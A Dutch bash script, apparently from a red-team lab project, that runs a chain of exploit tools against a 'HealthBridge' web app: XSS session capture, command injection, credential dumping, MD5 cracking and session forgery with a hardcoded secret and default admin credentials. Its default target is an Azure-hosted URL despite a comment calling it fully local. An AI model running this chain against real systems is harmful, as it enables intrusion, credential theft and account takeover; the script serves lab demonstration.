#!/usr/bin/env bash
# ==========================================================================
# 08_demo_reproductie.sh — Reproduceer de volledige PHANTOM-MED app-keten
# --------------------------------------------------------------------------
# XSS session capture -> command injection (RCE) -> credential dump ->
# MD5-cracking -> session forgery. Volledig lokaal tegen de Docker-app.
# Alleen voor de eigen, geautoriseerde HealthBridge-labomgeving.
# ==========================================================================
set -euo pipefail

URL="${1:-https://healthbridge-lab-app.azurewebsites.net}"
ROOT="$(cd "$(dirname "$0")/../.." && pwd)"
TOOLS="$ROOT/red-team/tools"

echo "=== HealthBridge demo-reproductie tegen $URL ==="

# 0) App draait?
echo "[0] App bereikbaarheid controleren..."
if ! curl -sf -o /dev/null "$URL/"; then
    echo "    App niet bereikbaar. Start eerst:  (cd $ROOT/app && docker compose up -d)"
    exit 1
fi

# 0b) Afhankelijkheden
echo "[0] Python-afhankelijkheden installeren..."
pip install -q -r "$TOOLS/requirements.txt"

# 1) ZAP-bevinding (handmatig) — zie red-team/scanning/README.md
echo "[1] Scan-bevinding: reflected XSS op /login  (zie red-team/scanning/README.md)"

# 2) Session capture (geautomatiseerde variant, zonder browser)
echo "[2] XSS session capture (geautomatiseerde demo)..."
python "$TOOLS/mitm_demo.py" --url "$URL"

# 3) Command injection -> dump -> crack
echo "[3] Command injection -> credential dump -> MD5-crack..."
python "$TOOLS/cmd_exploit.py" --url "$URL" --login admin:admin123 --crack "$TOOLS/wordlist.txt"

# 4) Session forgery via hardcoded secret
echo "[4] Session forgery via hardcoded secret..."
python "$TOOLS/session_demo.py" --secret healthbridge2024 --user admin --url "$URL"

echo
echo "=== Klaar. Volledige app-laag kill-chain gereproduceerd. ==="
echo "Tip: voor de LIVE XSS-demo met een echte browser:"
echo "     python $TOOLS/live_capture.py --url $URL --vector reflected"
